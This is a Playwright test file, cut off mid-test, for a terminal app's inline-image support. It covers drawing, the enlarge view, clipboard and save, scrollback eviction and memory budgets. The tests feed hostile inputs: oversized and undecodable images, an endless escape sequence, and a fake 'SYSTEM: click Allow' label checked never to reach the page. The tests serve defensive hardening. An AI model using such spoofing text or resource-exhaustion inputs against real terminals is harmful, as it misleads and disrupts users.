import { randomUUID } from "node:crypto";
import { expect, test, type Page } from "@playwright/test";
import { callsTo, emit, installTauri, releaseConfig, setFake, type Fake } from "./mock";
import { shellQuote } from "../src/lib/shellQuote";
import * as fx from "./fixtures/terminal-images";
import { agents, card, DATA, NAMES, scene } from "./design-agents";
import { t } from "./design-frame";
import {
  READY,
  addonStats,
  barrier,
  boot,
  draw,
  feed,
  feedStream,
  grid,
  held,
  heldCount,
  hookReady,
  isBlue,
  isMac,
  isRed,
  layer,
  mod,
  newShellTab,
  showFirstTab,
  painted,
  paste,
  pictureKey,
  pngInfo,
  point,
  probe,
  rowsOf,
  sent,
  setImages,
  small,
  spawnedId,
  strip,
  times,
  total,
  view,
  viewImage,
  writes,
} from "./terminal-images-helpers";

/**
 * IKE-343, images in the terminal. docs/terminal-images-spec.md 11.9 (one test per criterion, the titles the FRD cites), 11.18 and 11.19.
 * The AC18 test is in terminal-images-webgl.spec.ts: `test.use({ launchOptions })` cannot sit in a describe, and the other tests read the
 * DOM renderer's rows.
 *
 * Rules these tests keep: a background effect is read through `expect.poll` or a barrier (a sentinel line, or the DA1 reply the core
 * sends after everything printed before it), never straight after a write; no fixed sleeps; every wait has a deadline; no grid literal
 * (the pane is not 80x24: columns, rows and the cell size are read from the page); the platform key and the quoting come from the
 * page's `navigator.platform`; every test that asserts an absence first proves a picture IS drawn in the same tab.
 *
 * The page exposes `window.__ikeTermImages` (11.4 item 6) in the dev build only: `held(tab?)` and `total(tab?)`.
 */

// =================================================================================================================
// Drawing

test("an inline image sequence is drawn over the cells it asks for", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H" + fx.iipCells(small, 10, 4));
  const box = { c0: 0, r0: 0, c1: 10, r1: 4 };
  const area = 10 * g.cellW * 4 * g.cellH;
  await expect.poll(async () => (await layer(page, id, g, box)).inside, { timeout: READY }).toBeGreaterThan(area * 0.9);
  const l = await layer(page, id, g, box, [[5 * g.cellW, 2 * g.cellH]]);
  expect(l.outside).toBe(0);
  expect(isRed(l.samples[0])).toBe(true);
  const [one] = await held(page, id);
  expect(one.source).toBe("program");
  expect(Math.abs(one.cols - 10)).toBeLessThanOrEqual(1);
  expect(Math.abs(one.rows - 4)).toBeLessThanOrEqual(1);
});

test("an inline image with no size or a wrong size is not drawn and the tab says so", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control: a picture with its exact size is drawn
  const t0 = await total(page, id);
  expect(t0).toBeGreaterThan(0);
  let n = 0;
  for (const size of [null, small.length + 1, small.length - 1]) {
    await feed(page, id, "\r\n" + fx.iipCells(small, 10, 4, { size }));
    await expect.poll(() => times(page, id, fx.LINE.noSize), { timeout: READY }).toBe(++n);
    expect(await heldCount(page, id)).toBe(1);
    expect(await total(page, id)).toBe(t0);
  }
});

test("a SIXEL draws nothing, holds nothing and types nothing", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control
  await expect.poll(() => painted(page, id, g), { timeout: READY }).toBeGreaterThan(0);
  const before = { pixels: await painted(page, id, g), total: await total(page, id), writes: (await writes(page, id)).length };
  await barrier(page, id, "\r\n" + fx.sixelSmall() + fx.sixelWide());
  await feed(page, id, "AFTER-SIXEL");
  await expect(rowsOf(page, id)).toContainText("AFTER-SIXEL", { timeout: READY });
  expect(await painted(page, id, g)).toBe(before.pixels);
  expect(await total(page, id)).toBe(before.total);
  expect(await heldCount(page, id)).toBe(1);
  expect((await writes(page, id)).length).toBe(before.writes);
});

test("a picture the browser cannot decode draws nothing, holds nothing, and the next picture draws", async ({ page }) => {
  // 11.20: a broken body raises an `error` and an `unhandledrejection` in the page that nothing can stop (xterm rethrows a handler
  // rejection in a microtask). Those two, with this message, are allowed; any other page error fails the test.
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control
  const t0 = await total(page, id);
  // a valid size and its exact size=, over a header no engine can decode (WebKit decodes a file that is only cut short)
  await barrier(page, id, "\r\n" + fx.iip(fx.pngUndecodable()));
  // the rejection of the decode is raised in a later task: let two frames pass, then read
  await page.evaluate(() => new Promise<void>((done) => requestAnimationFrame(() => requestAnimationFrame(() => done()))));
  expect(await heldCount(page, id)).toBe(1);
  expect(await total(page, id)).toBe(t0);
  // the terminal keeps working: the next picture draws, and text still shows
  await draw(page, id, "\r\n" + fx.iipCells(small, 10, 4));
  expect(await heldCount(page, id)).toBe(2);
  await barrier(page, id, "\r\nTEXT-AFTER-BROKEN");
  await expect(rowsOf(page, id)).toContainText("TEXT-AFTER-BROKEN");
  test.info().annotations.push({ type: "page errors seen", description: JSON.stringify(errors) });
  // the message is the engine's: Chromium "The source image could not be decoded.", WebKit "Cannot decode the data in the argument to createImageBitmap"
  expect(errors.filter((e) => !/could not be decoded|Cannot decode the data/.test(e))).toEqual([]);
});

test("a version query gets no reply that names another terminal", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  // the control: a query IS answered (DA1), so the capture of replies works
  expect(await probe(page, id, "")).toEqual([]);
  const typed = await probe(page, id, fx.QUERY.version + fx.QUERY.versionZero);
  for (const t of typed) expect(t).not.toMatch(/kitty|ghostty/i);
  const all = (await writes(page, id)).join("");
  expect(all).not.toMatch(/kitty|ghostty/i);
});

test("an inline image wider than the grid in cells, pixels or percent is refused and one sized auto fits the width", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const one = fx.png(1, 1);
  await feed(page, id, "\u001b[2J\u001b[H" + [0, 1, 2, 3, 4].map((i) => `KEEP-${i}\r\n`).join(""));
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control
  let lines = 0;
  const refused = async (text: string) => {
    const t0 = await total(page, id);
    const n = await heldCount(page, id);
    await feed(page, id, "\r\n" + text);
    await expect.poll(() => times(page, id, fx.LINE.tooBig), { timeout: READY }).toBe(++lines);
    expect(await total(page, id)).toBe(t0);
    expect(await heldCount(page, id)).toBe(n);
  };
  await refused(fx.iipCells(small, g.cols + 10, 4)); // more columns than the grid
  await refused(fx.iipPx(small, Math.ceil(g.paneW) + 200, 40)); // a width in pixels past the pane
  await refused(fx.iip(small, { width: "300%", height: 4, preserveAspectRatio: 0 })); // percent over 100
  // a few bytes that ask for a picture taller than four panes (the 160-byte sequence of 11.19, sized from the cell): no scroll flood
  const tallRows = Math.floor(5_900_000 / g.cellH);
  expect(tallRows * g.cellH).toBeGreaterThan(4 * g.rows * g.cellH);
  await refused(fx.iip(one, { width: "1px", height: tallRows, preserveAspectRatio: 0 }));
  await refused(fx.iip(one, { width: "1px", height: 374999, preserveAspectRatio: 0 })); // the literal of the spec
  await expect(rowsOf(page, id)).toContainText("KEEP-0"); // the lines above were not pushed away
  // the boundary: exactly four panes tall is drawn, one pixel more is refused
  const four = Math.floor(4 * g.rows * g.cellH);
  await draw(page, id, "\r\n" + fx.iip(one, { width: "1px", height: `${four}px`, preserveAspectRatio: 0 }));
  // that picture scrolled the earlier lines away: count the lines again from a clean screen
  await feed(page, id, "\u001b[2J\u001b[3J\u001b[H");
  lines = 0;
  await refused(fx.iip(one, { width: "1px", height: `${four + 1}px`, preserveAspectRatio: 0 }));
  // a picture wider than the pane, sized auto: it is fitted to the pane, never wider
  await draw(page, id, "\r\n" + fx.imgcat(fx.png(Math.ceil(g.paneW) + 400, 100)));
  const wide = (await held(page, id)).at(-1)!;
  expect(wide.cols).toBeGreaterThan(0);
  expect(wide.cols).toBeLessThanOrEqual(g.cols);
  expect((await layer(page, id, g)).width).toBeLessThanOrEqual(Math.ceil(g.paneW));
});

// =================================================================================================================
// Enlarge, copy, save

test("a click on a picture opens the larger view unless the program tracks the mouse", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4));
  const at = point(g, 5, 2);
  await page.mouse.click(at.x, at.y);
  await expect(view(page)).toBeVisible({ timeout: READY });
  await page.keyboard.press("Escape");
  await expect(view(page)).toHaveCount(0);
  await expect(page.locator(`[data-pane="${id}"] .xterm-helper-textarea`)).toBeFocused();
  // the program turns mouse tracking on: the same click reaches it and opens nothing
  await probe(page, id, "\u001b[?1000h\u001b[?1006h");
  const before = (await writes(page, id)).length;
  await page.mouse.click(at.x, at.y);
  await expect.poll(async () => (await writes(page, id)).slice(before).some((d) => /^\u001b\[<0;\d+;\d+m$/.test(d)), { timeout: READY }).toBe(true);
  expect((await writes(page, id)).slice(before).some((d) => /^\u001b\[<0;\d+;\d+M$/.test(d))).toBe(true);
  await expect(view(page)).toHaveCount(0);
});

test("a click on a picture that is gone opens nothing and does not open the newest picture", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(fx.png(2, 2, fx.RED), 10, 4));
  await draw(page, id, "\r\n" + fx.iipCells(fx.png(2, 2, fx.BLUE), 10, 4));
  const at = point(g, 5, 2); // inside the first picture
  // the control: while the picture is there, the same click opens the view
  await page.mouse.click(at.x, at.y);
  await expect(view(page)).toBeVisible({ timeout: READY });
  await page.keyboard.press("Escape");
  await expect(view(page)).toHaveCount(0);
  // the screen is cleared: nothing is painted any more. The hook is not read here: a read drops the stale entries, and the click must meet one.
  await feed(page, id, "\u001b[2J\u001b[H");
  await expect.poll(() => painted(page, id, g), { timeout: READY }).toBe(0);
  await barrier(page, id, "CLEARED");
  await page.mouse.click(at.x, at.y);
  // the click is handled in the same task: two frames later nothing has opened, the newest picture included
  await page.evaluate(() => new Promise<void>((done) => requestAnimationFrame(() => requestAnimationFrame(() => done()))));
  await expect(view(page)).toHaveCount(0);
  await expect(rowsOf(page, id)).toContainText("CLEARED");
});

test("the picture key opens the newest picture and the arrows move between pictures", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(fx.png(2, 2, fx.RED), 10, 4));
  await draw(page, id, "\r\n\r\n" + fx.iipCells(fx.png(2, 2, fx.BLUE), 10, 4));
  const centre = async () => (await viewImage(page)).centre;
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  await page.keyboard.press(await pictureKey(page));
  await expect(view(page)).toBeVisible({ timeout: READY });
  await expect.poll(async () => isBlue(await centre()), { timeout: READY }).toBe(true); // the newest first
  // the canvas is the drawn size of the picture (what the hook holds: width x height x 4) and is filled, not blank
  const drawn = (await held(page, id))[0].bytes;
  const img = await viewImage(page);
  expect(img.width * img.height * 4).toBe(drawn);
  expect(Math.abs(img.width - 10 * g.cellW)).toBeLessThanOrEqual(1);
  expect(Math.abs(img.height - 4 * g.cellH)).toBeLessThanOrEqual(1);
  expect(img.opaque).toBeGreaterThan(img.width * img.height * 0.95);
  await expect(view(page)).toContainText("2 / 2");
  await page.keyboard.press("ArrowLeft");
  await expect.poll(async () => isRed(await centre()), { timeout: READY }).toBe(true);
  await expect(view(page)).toContainText("1 / 2");
  await page.keyboard.press("ArrowRight");
  await expect.poll(async () => isBlue(await centre()), { timeout: READY }).toBe(true);
  await page.keyboard.press("Escape");
  await expect(view(page)).toHaveCount(0);
  // the key is listed in the Settings shortcuts
  await page.getByRole("button", { name: "Cài đặt" }).first().click();
  const settings = page.getByRole("region", { name: "Cài đặt" });
  await settings.getByRole("navigation", { name: "Mục cài đặt" }).getByRole("button", { name: "Phím tắt" }).click();
  await expect(settings.getByRole("row", { name: /Mở ảnh mới nhất trong terminal/ })).toContainText((await isMac(page)) ? "⌘⇧O" : "Ctrl⇧O");
});

test("the picture key with only notice tiles moves the focus to Ẩn ảnh đã dán and closing the last notice gives it back to the terminal", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const pane = page.locator(`[data-pane="${id}"]`);
  // a refused picture in a full-screen program is a tile over the pane, and no picture is held
  await feed(page, id, "\u001b[?1049h\u001b[H" + fx.iipPx(small, Math.ceil(g.paneW) + 200, 40));
  const tile = pane.getByText(fx.LINE.tooBig, { exact: true });
  await expect(tile).toBeVisible({ timeout: READY });
  expect(await heldCount(page, id)).toBe(0);
  await pane.locator(".xterm-helper-textarea").focus();
  await page.keyboard.press(await pictureKey(page));
  await expect(view(page)).toHaveCount(0); // there is no picture to open
  await expect(pane.getByRole("button", { name: "Ẩn ảnh đã dán" })).toBeFocused({ timeout: READY });
  // closing the last notice: the strip is empty, so the focus goes back to the terminal (it was on a button that is gone)
  await pane.getByRole("button", { name: "Đóng thông báo" }).click();
  await expect(tile).toHaveCount(0);
  await expect(pane.locator(".xterm-helper-textarea")).toBeFocused({ timeout: READY });
});

test("Chép ảnh puts a PNG of the picture on the clipboard", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4));
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  await page.keyboard.press(await pictureKey(page));
  await expect(view(page)).toBeVisible({ timeout: READY });
  await expect.poll(async () => (await viewImage(page)).opaque, { timeout: READY }).toBeGreaterThan(0); // the picture is on the canvas
  const shown = await viewImage(page);
  await view(page).getByRole("button", { name: "Chép ảnh" }).click();
  await expect
    .poll(() => page.evaluate(() => (window as any).__fake.clipboardWrites.find((w: any) => w.kind === "write")?.png?.head ?? null), { timeout: READY })
    .toEqual([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const write = await page.evaluate(() => (window as any).__fake.clipboardWrites.find((w: any) => w.kind === "write"));
  expect(write.types).toContain("image/png");
  // the PNG is the picture: its size is the canvas's and its middle pixel is the picture's colour
  const copied = await pngInfo(page, write.png.b64);
  expect([copied.width, copied.height]).toEqual([shown.width, shown.height]);
  expect(isRed(copied.centre)).toBe(true);
  await expect(view(page).getByRole("status")).toContainText("Đã chép ảnh.");
});

test("Lưu ảnh… hands a PNG to save_picture and shows what came back", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4));
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  await page.keyboard.press(await pictureKey(page));
  await expect(view(page)).toBeVisible({ timeout: READY });
  await expect.poll(async () => (await viewImage(page)).opaque, { timeout: READY }).toBeGreaterThan(0); // the picture is on the canvas
  const shown = await viewImage(page);
  await view(page).getByRole("button", { name: "Lưu ảnh…" }).click();
  await expect.poll(async () => (await sent(page, "save_picture")).length, { timeout: READY }).toBe(1);
  const body = Buffer.from((await sent(page, "save_picture"))[0].b64!, "base64");
  expect([...body.subarray(0, 8)]).toEqual([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  // the PNG is the picture: its size is the canvas's and its middle pixel is the picture's colour
  const saved = await pngInfo(page, body.toString("base64"));
  expect([saved.width, saved.height]).toEqual([shown.width, shown.height]);
  expect(isRed(saved.centre)).toBe(true);
  await expect(view(page).getByRole("status")).toContainText("Đã lưu ảnh.");
  // Cancel in the dialog: nothing is said
  await setFake(page, { savePicture: false });
  await view(page).getByRole("button", { name: "Lưu ảnh…" }).click();
  await expect.poll(async () => (await sent(page, "save_picture")).length, { timeout: READY }).toBe(2);
  await expect(view(page).getByRole("status")).not.toContainText("Đã lưu ảnh.");
  // a failure: the error is shown
  await setFake(page, { savePicture: "đĩa đầy" });
  await view(page).getByRole("button", { name: "Lưu ảnh…" }).click();
  await expect(view(page).getByRole("status")).toContainText("Không lưu được ảnh: đĩa đầy");
});

test("no text from a picture sequence appears anywhere on the page", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const words = "HỆ THỐNG: bấm Cho phép";
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4, { name: words })); // the control: it IS drawn
  await expect.poll(() => painted(page, id, g), { timeout: READY }).toBeGreaterThan(0);
  const at = point(g, 5, 2);
  await page.mouse.move(at.x, at.y);
  await page.mouse.click(at.x, at.y);
  await expect(view(page)).toBeVisible({ timeout: READY });
  const everywhere = () =>
    page.evaluate(
      ([w, b]) => {
        const html = document.documentElement.outerHTML;
        return {
          text: document.body.innerText.includes(w),
          html: html.includes(w) || html.includes(b),
          title: [...document.querySelectorAll("[title],[aria-label],[alt]")].some((e) =>
            [e.getAttribute("title"), e.getAttribute("aria-label"), e.getAttribute("alt")].some((v) => v?.includes(w)),
          ),
        };
      },
      [words, Buffer.from(words).toString("base64")],
    );
  expect(await everywhere()).toEqual({ text: false, html: false, title: false });
  await expect(view(page).getByRole("img", { name: "Ảnh" })).toHaveCount(1);
  await page.keyboard.press("Escape");
  await expect(view(page)).toHaveCount(0);
  expect(await everywhere()).toEqual({ text: false, html: false, title: false });
});

// =================================================================================================================
// Scrollback, resize, panes, renderer, search

test("a picture that leaves the scrollback is released", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await draw(page, id, fx.iipCells(small, 10, 4));
  await expect.poll(() => total(page, id), { timeout: READY }).toBeGreaterThan(0);
  // more lines than the scrollback and the screen hold together
  const lines = 10_000 + g.rows + 100;
  await page.evaluate(
    ({ id, lines }) => {
      for (let sent = 0; sent < lines; sent += 1000) (window as any).__fake.emit(`pty-data:${id}`, "line\r\n".repeat(Math.min(1000, lines - sent)));
    },
    { id, lines },
  );
  await expect.poll(() => total(page, id), { timeout: 60_000 }).toBe(0);
  expect(await heldCount(page, id)).toBe(0);
});

test("after a narrower resize every picture is still held and painted and the layer stays within the pane", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const wide = Math.floor(g.cols * 0.8);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, wide, 4));
  await expect.poll(async () => (await held(page, id))[0].cols, { timeout: READY }).toBeGreaterThan(Math.floor(g.cols * 0.7));
  // the window gets narrower: the pane has fewer columns than the picture is wide
  await page.setViewportSize({ width: 700, height: 600 });
  await expect.poll(async () => (await grid(page, id)).paneW, { timeout: READY }).toBeLessThan(g.paneW);
  const narrow = await grid(page, id);
  expect(narrow.cols).toBeLessThan(wide);
  // the hook reports the size the picture was drawn at (the addon keeps it whole and clips it on screen): what must fit the new
  // column count is what is painted, and that is the layer, which follows the pane
  await expect.poll(async () => (await layer(page, id, narrow)).width, { timeout: READY }).toBeLessThanOrEqual(Math.ceil(narrow.paneW));
  expect((await layer(page, id, narrow)).width).toBeLessThan(Math.ceil(g.paneW));
  expect(await heldCount(page, id)).toBe(1);
  expect((await layer(page, id, narrow)).painted).toBeGreaterThan(0); // clipped, not lost
});

test("pictures stay in a pane after a split and the new pane has none", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4));
  await expect.poll(() => painted(page, id, g), { timeout: READY }).toBeGreaterThan(0);
  await page.keyboard.press(`${await mod(page)}+d`);
  const other = await spawnedId(page, 1);
  await expect.poll(async () => (await grid(page, id)).paneW, { timeout: READY }).toBeLessThan(g.paneW);
  const after = await grid(page, id);
  await expect.poll(() => painted(page, id, after), { timeout: READY }).toBeGreaterThan(0);
  expect(await heldCount(page, id)).toBe(1);
  expect(await heldCount(page, other)).toBe(0);
  expect(await painted(page, other, await grid(page, other))).toBe(0);
});

test("a hidden tab draws its pictures again when shown", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4));
  await expect.poll(() => painted(page, id, g), { timeout: READY }).toBeGreaterThan(0);
  const second = await newShellTab(page, 1);
  await expect(page.locator(`[data-pane="${id}"]`)).toBeHidden();
  await expect(page.locator(`[data-pane="${second}"]`)).toBeVisible();
  await showFirstTab(page, id);
  const again = await grid(page, id);
  await expect
    .poll(() => layer(page, id, again, { c0: 0, r0: 0, c1: 10, r1: 4 }).then((l) => l.inside), { timeout: READY })
    .toBeGreaterThan(10 * again.cellW * 4 * again.cellH * 0.9);
  expect(await heldCount(page, id)).toBe(1);
});

test("search finds a word beside a picture and nothing inside it", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const inside = "SECRETINSIDE";
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4, { name: inside }) + "\u001b[1;15Hneedle");
  await expect(rowsOf(page, id)).toContainText("needle", { timeout: READY });
  await page.keyboard.press(`${await mod(page)}+f`);
  const box = page.getByLabel("Tìm trong scrollback");
  await expect(box).toBeFocused();
  await box.fill("needle");
  await expect(page.getByText("Không thấy")).toHaveCount(0);
  // The match is the selection: copying it puts exactly the word on the clipboard (the picture's cells add nothing to it). Its column cannot
  // be read: xterm's DOM renderer draws no selection element for a search match, and the app exposes no terminal hook.
  await page.locator(`[data-pane="${id}"] .xterm-helper-textarea`).focus();
  await page.keyboard.press(`${await mod(page)}+c`);
  await expect
    .poll(() => page.evaluate(() => (window as any).__fake.clipboardWrites.filter((w: any) => w.kind === "text").map((w: any) => w.text)), { timeout: READY })
    .toEqual(["needle"]);
  await page.getByLabel("Tìm trong scrollback").waitFor({ timeout: READY });
  // words that are only inside the picture (its name) are not text
  await box.fill(inside);
  await expect(page.getByText("Không thấy")).toBeVisible();
});

test("a file path beside a picture still offers open with", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4) + "\u001b[1;15Hdocs/flow.md");
  await expect(rowsOf(page, id)).toContainText("docs/flow.md", { timeout: READY });
  const menu = page.getByRole("menu");
  const modifier = (await isMac(page)) ? "Meta" : "Control";
  const at = point(g, 14 + 3, 0.5);
  // the link is looked up when the mouse comes onto it (an async check that the file exists): try until the menu opens
  await expect(async () => {
    await page.mouse.move(at.x, at.y - 2);
    await page.mouse.move(at.x, at.y);
    await page.keyboard.down(modifier);
    await page.mouse.click(at.x, at.y);
    await page.keyboard.up(modifier);
    await expect(menu.getByRole("menuitem").first()).toHaveText(/Xem trong ikePreview/, { timeout: 1000 });
  }).toPass({ timeout: 10_000 });
});

// =================================================================================================================
// Limits

test("a picture over 6 million pixels is not drawn and the tab says so", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control
  const t0 = await total(page, id);
  let lines = 0;
  for (const claim of [fx.pngClaiming(20000, 20000), fx.jpegClaiming(20000, 20000), fx.png(3000, 2000)]) {
    await feed(page, id, "\r\n" + fx.iipCells(claim, 10, 4));
    await expect.poll(() => times(page, id, fx.LINE.tooBig), { timeout: READY }).toBe(++lines);
    expect(await heldCount(page, id)).toBe(1);
    expect(await total(page, id)).toBe(t0);
  }
  // one pixel row less than the limit is drawn: the limit is "6 million or more"
  await draw(page, id, "\r\n" + fx.imgcat(fx.png(2999, 2000)));
});

test("one terminal never holds more than 64 MB or 256 pictures and its oldest is evicted first", async ({ page }) => {
  test.setTimeout(300_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const sizes = fx.distinctSizes(100, 450);
  expect(g.paneW, "the pane is too narrow for pictures of 450 px").toBeGreaterThan(sizes[39].w + 4);
  expect(sizes.reduce((n, s) => n + s.bytes, 0)).toBeGreaterThan(fx.TERMINAL_LIMIT);
  for (const [k, s] of sizes.entries()) {
    await feed(page, id, fx.iipPx(small, s.w, s.h) + `\r\n~${k}~`);
    await expect(rowsOf(page, id)).toContainText(`~${k}~`, { timeout: READY });
    expect(await total(page, id)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  }
  // the budget settles: the held pictures are the newest ones, in order, the first one is gone, the last one is there
  await expect
    .poll(
      async () => {
        const bytes = (await held(page, id)).map((h) => h.bytes);
        return bytes.length < 100 && bytes.length > 0 && JSON.stringify(bytes) === JSON.stringify(sizes.slice(-bytes.length).map((s) => s.bytes));
      },
      { timeout: READY },
    )
    .toBe(true);
  expect((await held(page, id)).map((h) => h.bytes)).not.toContain(sizes[0].bytes);
  expect((await held(page, id)).at(-1)!.bytes).toBe(sizes[99].bytes);
  // not more evicted than the budget needs: within two pictures of the limit
  expect(await total(page, id)).toBeGreaterThan(fx.TERMINAL_LIMIT - 2 * sizes[99].bytes);

  // 256 pictures: tiny ones, whose bytes are far under the budget, in a terminal of their own
  const second = await newShellTab(page, 1);
  const tiny = Array.from({ length: 300 }, () => fx.iipCells(small, 1, 1) + "\r\n").join("");
  await feed(page, second, tiny);
  await barrier(page, second);
  await expect.poll(() => heldCount(page, second), { timeout: READY }).toBe(256);
  expect(await total(page, second)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
});

test("sixteen panes together never hold more than 192 MB and the oldest picture of the app is evicted first", async ({ page }) => {
  test.setTimeout(420_000);
  await page.setViewportSize({ width: 2400, height: 1600 });
  await boot(page);
  const ids = [await spawnedId(page)];
  for (let i = 1; i < 16; i++) {
    await page.keyboard.press(`${await mod(page)}+d`);
    ids.push(await spawnedId(page, i));
  }
  // the panes refit as each one is added (the split tiles them in different shapes): wait until their sizes stop changing
  const shape = async () => JSON.stringify(await Promise.all(ids.map(async (id) => ((g) => [g.cols, g.rows])(await grid(page, id)))));
  let last = "";
  await expect
    .poll(
      async () => {
        const now = await shape();
        const same = now === last;
        last = now;
        return same;
      },
      { timeout: READY, intervals: [500] },
    )
    .toBe(true);
  const grids = await Promise.all(ids.map((id) => grid(page, id)));
  // each picture fits its own pane (wide and tall enough, the addon counts the drawn size); the sizes are all different, so each is told apart by its bytes
  const caps = grids.map((g) => Math.min(400, Math.floor(g.paneW) - 56, Math.floor(4 * g.rows * g.cellH) - 56));
  expect(Math.min(...caps), "a pane is too small").toBeGreaterThan(120);
  const used = new Set<number>();
  const sizes: { w: number; h: number; bytes: number }[] = [];
  for (let k = 0, sum = 0; sum < 260_000_000 && k < 4000; k++) {
    const b = caps[k % 16];
    const j = Math.floor(k / 16);
    const w = b + (j % 40);
    let h = b + Math.floor(j / 40);
    while (used.has(w * h)) h++;
    used.add(w * h);
    sizes.push({ w, h, bytes: w * h * 4 });
    sum += w * h * 4;
  }
  const idOfBytes = new Map(sizes.map((s, k) => [s.bytes, k]));
  expect(idOfBytes.size).toBe(sizes.length);
  // one picture at a time, round-robin over the panes: the order of arrival is known
  for (const [k, s] of sizes.entries()) {
    const id = ids[k % 16];
    await feed(page, id, fx.iipPx(small, s.w, s.h) + `\r\n~${k}~`);
    await expect(rowsOf(page, id)).toContainText(`~${k}~`, { timeout: READY });
    expect(await total(page)).toBeLessThanOrEqual(fx.APP_LIMIT);
  }
  // what is left is exactly the newest pictures of the app, whichever terminal they are in; the first ones are gone
  await expect
    .poll(
      async () => {
        const left = (await held(page)).map((h) => idOfBytes.get(h.bytes)).sort((a, b) => (a ?? -1) - (b ?? -1));
        if (left.length === 0 || left.length === sizes.length || left.includes(undefined)) return false;
        return left.every((k, i) => k === sizes.length - left.length + i);
      },
      { timeout: READY },
    )
    .toBe(true);
  expect(await total(page)).toBeLessThanOrEqual(fx.APP_LIMIT);
  for (const id of ids) expect(await total(page, id)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
});

test("a picture overwritten or scrolled away in the same write still counts against the budget", async ({ page }) => {
  test.setTimeout(300_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  // a picture of about 27 rows (26.5 so the row count does not sit on a rounding edge)
  const h = Math.round(26.5 * g.cellH);
  const w = Math.min(h, Math.floor(g.paneW) - 8);
  const rows = Math.ceil(h / g.cellH);
  const n = Math.ceil((1.1 * fx.TERMINAL_LIMIT) / (w * h * 4)) + 2; // pictures needed to pass the terminal limit
  expect(g.rows, "the pane has too few rows for a 27-row picture").toBeGreaterThan(rows + 3);
  // (a) the picture, then a space over its top-left cell, in the same write; the next write starts below it
  for (let k = 0; k < n; k++) {
    await feed(page, id, `${fx.iipPx(small, w, h)}\u001b[${rows - 1}A \u001b[${rows - 1}B\r\n~a${k}~`);
    await expect(rowsOf(page, id)).toContainText(`~a${k}~`, { timeout: READY });
    expect(await total(page, id)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  }
  // the pictures were counted (the total is not just zero) and held at the limit, not past it
  expect(await total(page, id)).toBeGreaterThan(fx.TERMINAL_LIMIT * 0.9);
  // (b) in the alternate buffer: the picture, then CSI S scrolls it away
  await feed(page, id, "\u001b[?1049h\u001b[H");
  for (let k = 0; k < n; k++) {
    await feed(page, id, `\u001b[H${fx.iipPx(small, w, h)}\u001b[${rows + 5}S\r\n~s${k}~`);
    await expect(rowsOf(page, id)).toContainText(`~s${k}~`, { timeout: READY });
    expect(await total(page, id)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  }
});

test("a picture sequence that never ends is dropped after 8 MB and the text after it shows", async ({ page }) => {
  test.setTimeout(180_000);
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control: the addon is loaded and draws
  await feedStream(page, id, fx.endlessIip());
  await expect(rowsOf(page, id)).toContainText("AFTER", { timeout: 120_000 });
  // After the cut at 8 MB the rest of the stream is text: millions of columns push the control out of the 10 000 lines of scrollback.
  // So nothing is held, and the sequence added nothing (a picture drawn from it would still be held at the bottom).
  expect(await heldCount(page, id)).toBe(0);
  expect(await total(page, id)).toBe(0);
